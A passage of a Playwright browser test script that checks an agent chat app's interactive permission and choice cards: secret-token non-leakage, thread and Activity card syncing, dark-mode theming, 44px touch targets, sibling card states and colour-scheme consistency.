  assert.equal(harness.state.savedKeys['contacts-sync']?.len, secretToken.length)
  assert.ok(!JSON.stringify(harness.state.messages).includes(secretToken), 'Secret leaked into thread messages!')
  assert.ok(!JSON.stringify(harness.state.logs).includes(secretToken), 'Secret leaked into request logs!')
  console.log('PASS  3. four_card_flows_reply_drag_rank_secret_key_and_declared_outside_send')

  // 5. Plugin pending-card seam synced between thread & Activity
  const pluginCard = {
    id: 'pc-deadbeef00001111',
    source: 'plugin',
    plugin: 'google',
    thread_id: harness.threadId,
    persona: 'ada',
    title: 'Let Ada read your email with Alex?',
    kicker: 'Google · sam@example.com',
    html: '<div class="ask">Let Ada read your email with Alex?</div><div class="quiet"><b>Google says</b>This agent wants to read content from outside its approved list.</div><div class="btns"><button class="btn primary" data-reply="Always allow reading mail">Always allow reading mail</button><button class="btn" data-reply="Don’t allow">Don’t allow</button></div>',
    send: ['accounts.google.com'],
    outside_hosts: ['accounts.google.com'],
    send_labels: { 'accounts.google.com': 'Google' },
    status: 'pending',
    closed: false,
    created_at: new Date().toISOString(),
  }
  harness.state.pendingCards.push(pluginCard)
  harness.publishCard({ card: pluginCard, pending_cards: [pluginCard] })
  await page.waitForSelector(`[data-card-id="${pluginCard.id}"]`, { timeout: 8000 })
  await page.waitForSelector('.rail-count', { timeout: 8000 })
  assert.equal(await page.locator('.settings-utility-dot').count(), 0)

  // Open Activity and verify the same card waits under "Waiting on you", then answer from Activity!
  await page.click('button[aria-label^="Activity"]')
  await page.waitForSelector('.activity-waiting', { timeout: 8000 })
  const activityCardSel = `.activity-waiting [data-card-id="${pluginCard.id}"]`
  await page.locator(activityCardSel).scrollIntoViewIfNeeded()
  await clickInCard(page, activityCardSel, 'button[data-reply="Always allow reading mail"]')
  await waitUntil(async () => (await page.locator(activityCardSel).count()) === 0, 'activity card cleared')
  await page.click('button[aria-label="Close Activity"]')
  // Thread card is cleared too and receipt appeared!
  assert.equal(await page.locator(`.tt-pending-card-line [data-card-id="${pluginCard.id}"]`).count(), 0)
  await waitUntil(async () => (await page.locator('.tt-bubble-receipt').allTextContents()).some((t) => t.includes('Always allow reading mail')), 'plugin card receipt')
  console.log('PASS  5. plugin_pending_card_syncs_between_thread_and_activity')

  // 6. Dark mode token sync & 44px layout touch targets on 390px phone viewport
  await page.setViewportSize({ width: 390, height: 844 })
  await page.evaluate(() => { document.documentElement.dataset.theme = 'dark' })
  const openCloseFrame = await cardInnerFrame(page, closeSel)
  await waitUntil(async () => (await openCloseFrame.locator('html').getAttribute('data-theme')) === 'dark', 'card iframe dark theme')
  const btnBox = await openCloseFrame.locator('button.btn.primary').boundingBox()
  const closeLayout = await page.locator(`${closeSel} .thread-card-close`).evaluate((el) => ({ w: el.offsetWidth, h: el.offsetHeight }))
  assert.ok(btnBox && btnBox.height >= 43.5, `Card button height < 44px: ${btnBox?.height}`)
  assert.ok(closeLayout.h >= 44 && closeLayout.w >= 44, `Close × layout target < 44px: ${JSON.stringify(closeLayout)}`)
  if (SHOT_DIR) {
    await fsp.mkdir(SHOT_DIR, { recursive: true })
    await page.screenshot({ path: path.join(SHOT_DIR, 'probe-phone-dark.png') })
  }
  console.log('PASS  6. live_theme_dark_light_sync_and_44px_touch_targets')

  // 7. No blank boxes while loading + answering one card leaves siblings open
  //    through the agent's card reply and owner messages until agent moves on.
  await page.setViewportSize({ width: 1440, height: 900 })
  await page.evaluate(() => { document.documentElement.dataset.theme = 'light' })
  let holdFrame = true
  const releaseFrames = []
  const routeHandler = async (route) => {
    if (holdFrame) {
      await new Promise((resolve) => releaseFrames.push(resolve))
    }
    await route.continue().catch(() => {})
  }
  await page.route('**/card-frame.html*', routeHandler)
  const trioMsg = harness.addAgentMessage([
    'Three sibling cards to answer one at a time:',
    '',
    '```card First sibling',
    '<div class="ask">First choice</div><div class="btns"><button class="btn primary" data-reply="Alpha">Alpha</button></div>',
    '```',
    '',
    '```card Second sibling',
    '<div class="ask">Second choice</div><div class="btns"><button class="btn primary" data-reply="Beta">Beta</button></div>',
    '```',
    '',
    '```card Third sibling',
    '<div class="ask">Third choice</div><div class="btns"><button class="btn primary" data-reply="Gamma">Gamma</button></div>',
    '```',
  ].join('\n'))

  const s0 = `[data-card-id="${trioMsg.id}:0"]`
  const s1 = `[data-card-id="${trioMsg.id}:1"]`
  const s2 = `[data-card-id="${trioMsg.id}:2"]`
  await page.waitForSelector(s0, { state: 'attached', timeout: 8000 })
  await page.waitForSelector(s2, { state: 'attached', timeout: 8000 })
  const loadingState = await page.evaluate(([a, b, c]) => [a, b, c].map((sel) => {
    const el = document.querySelector(sel)
    const r = el?.getBoundingClientRect()
    return { loading: el?.classList.contains('loading'), h: Math.round(r?.height ?? -1), opacity: el ? getComputedStyle(el).opacity : null }
  }), [s0, s1, s2])
  for (const row of loadingState) {
    assert.equal(row.loading, true, `Expected loading class while frame loads: ${JSON.stringify(row)}`)
    assert.equal(row.h, 0, `Loading card must not draw a fixed-height blank box: ${JSON.stringify(row)}`)
    assert.equal(row.opacity, '0', `Loading card must stay invisible until sized: ${JSON.stringify(row)}`)
  }

  holdFrame = false
  while (releaseFrames.length) releaseFrames.shift()()
  await cardInnerFrame(page, s0)
  await cardInnerFrame(page, s1)
  await cardInnerFrame(page, s2)
  await page.unroute('**/card-frame.html*', routeHandler)
  await waitUntil(async () => !(await page.locator(s0).evaluate((el) => el.classList.contains('loading'))), 'trio card 0 revealed')
  await waitUntil(async () => !(await page.locator(s1).evaluate((el) => el.classList.contains('loading'))), 'trio card 1 revealed')
  await waitUntil(async () => !(await page.locator(s2).evaluate((el) => el.classList.contains('loading'))), 'trio card 2 revealed')

  // Answer card 0, then agent replies to card 0 (`card_reply_to: trioMsg.id`) -> cards 1 & 2 stay open!
  await clickInCard(page, s0, 'button[data-reply="Alpha"]')
  await waitUntil(async () => (await page.locator(s0).getAttribute('data-card-state')) === 'answered', 'trio card 0 answered')
  harness.addAgentMessage('Got Alpha — the other two cards are still waiting.', { card_reply_to: trioMsg.id })
  await page.locator('.tt-message', { hasText: 'Got Alpha — the other two cards are still waiting.' }).waitFor({ timeout: 8000 })
  assert.equal(await page.locator(s1).getAttribute('data-card-state'), 'open', 'Sibling card 1 must stay open after card reply')
  assert.equal(await page.locator(s2).getAttribute('data-card-state'), 'open', 'Sibling card 2 must stay open after card reply')

  // Answer card 1 -> succeeds! Then owner types a message -> card 2 STILL stays open!
  await clickInCard(page, s1, 'button[data-reply="Beta"]')
  await waitUntil(async () => (await page.locator(s1).getAttribute('data-card-state')) === 'answered', 'trio card 1 answered')
  harness.addAgentMessage('Got Beta too.', { card_reply_to: trioMsg.id })
  harness.addOwnerMessage('Actually let us talk about something else.')
  await page.locator('.tt-message', { hasText: 'Actually let us talk about something else.' }).waitFor({ timeout: 8000 })
  assert.equal(await page.locator(s2).getAttribute('data-card-state'), 'open', 'Owner typing must not expire sibling card 2')

  // Agent moves on (no card_reply_to) -> card 2 marks stale!
  harness.addAgentMessage('Sure, moving on to the new topic.')
  await waitUntil(async () => (await page.locator(s2).getAttribute('data-card-state')) === 'stale', 'sibling card 2 expires when agent moves on')
  console.log('PASS  7. siblings_stay_open_across_card_replies_and_no_blank_loading_frames')

  // 8. Single calm surface: color-scheme stays locked across outer iframe, card-host,
  //    and card-frame even when OS prefers-color-scheme opposes data-theme.
  await ctx.close()
  const mismatchCtx = await browser.newContext({ viewport: { width: 390, height: 844 }, colorScheme: 'dark' })
  const mismatchPage = await mismatchCtx.newPage()
  const surfaceMsg = harness.addAgentMessage([
    'One calm surface check:',
    '',
    '```card Surface check',
    '<form data-loam-reply><div class="ask">Pick a surface</div><div class="row"><span></span><button class="btn primary" type="submit">Send</button></div></form>',
    '```',
  ].join('\n'))
  await mismatchPage.goto(`${harness.appUrl}/threads/${harness.threadId}`, { waitUntil: 'domcontentloaded' })
  await mismatchPage.evaluate(() => { document.documentElement.dataset.theme = 'light' })
  const surfSel = `[data-card-id="${surfaceMsg.id}:0"]`
  const surfInner = await cardInnerFrame(mismatchPage, surfSel)
  await waitUntil(async () => (await surfInner.locator('html').getAttribute('data-theme')) === 'light', 'surface card synced to light')
  const surfOuterEl = await mismatchPage.$(`${surfSel} iframe.thread-card-frame`)
  const surfHost = await surfOuterEl.contentFrame()
  const outerIframeCS = await mismatchPage.locator(`${surfSel} iframe.thread-card-frame`).evaluate((el) => getComputedStyle(el).colorScheme)
  const hostCS = await surfHost.evaluate(() => ({
    html: getComputedStyle(document.documentElement).colorScheme,
    child: getComputedStyle(document.querySelector('iframe')).colorScheme,
  }))
  const innerCS = await surfInner.evaluate(() => getComputedStyle(document.documentElement).colorScheme)
  assert.equal(outerIframeCS, 'light')
  assert.equal(hostCS.html, 'light')
  assert.equal(hostCS.child, 'light')
  assert.equal(innerCS, 'light')
  await mismatchCtx.close()
  console.log('PASS  8. single_surface_color_scheme_lockstep_across_mismatched_os_scheme')

  console.log('\nALL 8 CHROMIUM CARD CHECKS PASSED')
} finally {
  await browser.close()
  await harness.close()
  await traps.close()
}
